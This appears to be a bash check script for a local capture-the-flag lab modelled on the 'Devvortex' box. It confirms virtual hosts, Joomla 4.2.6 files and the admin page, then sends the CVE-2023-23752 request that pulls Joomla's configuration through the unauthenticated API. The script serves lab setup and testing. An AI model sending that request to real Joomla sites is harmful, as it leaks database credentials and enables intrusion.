#!/bin/bash
set -euo pipefail
URL="${1:-http://127.0.0.1:8080}"
echo '[1/5] public virtual host'
curl -fsS -H 'Host: devvortex.test' "$URL/" | grep -q DEVVORTEX
echo '[2/5] Joomla robots.txt'
robots="$(curl -fsS -H 'Host: dev.devvortex.test' "$URL/robots.txt")"
grep -Fq 'Disallow: /administrator/' <<< "$robots"
grep -Fq 'Disallow: /api/' <<< "$robots"
echo '[3/5] Joomla 4.2.6 version file'
curl -fsS -H 'Host: dev.devvortex.test' "$URL/administrator/manifests/files/joomla.xml" | grep -q '<version>4.2.6</version>'
echo '[4/5] Joomla administrator'
curl -fsS -H 'Host: dev.devvortex.test' "$URL/administrator/" | grep -qi 'joomla\|login'
echo '[5/5] CVE-2023-23752 configuration disclosure'
curl -fsS -H 'Host: dev.devvortex.test' -H 'Accept: application/vnd.api+json' "$URL/api/index.php/v1/config/application?public=true" | python3 -c 'import json,sys; d=json.load(sys.stdin); assert isinstance(d.get("data"), list) and d["data"], "unexpected Joomla API response"'
echo 'PASS: public site, Joomla robots.txt, administrator, version and configuration disclosure'
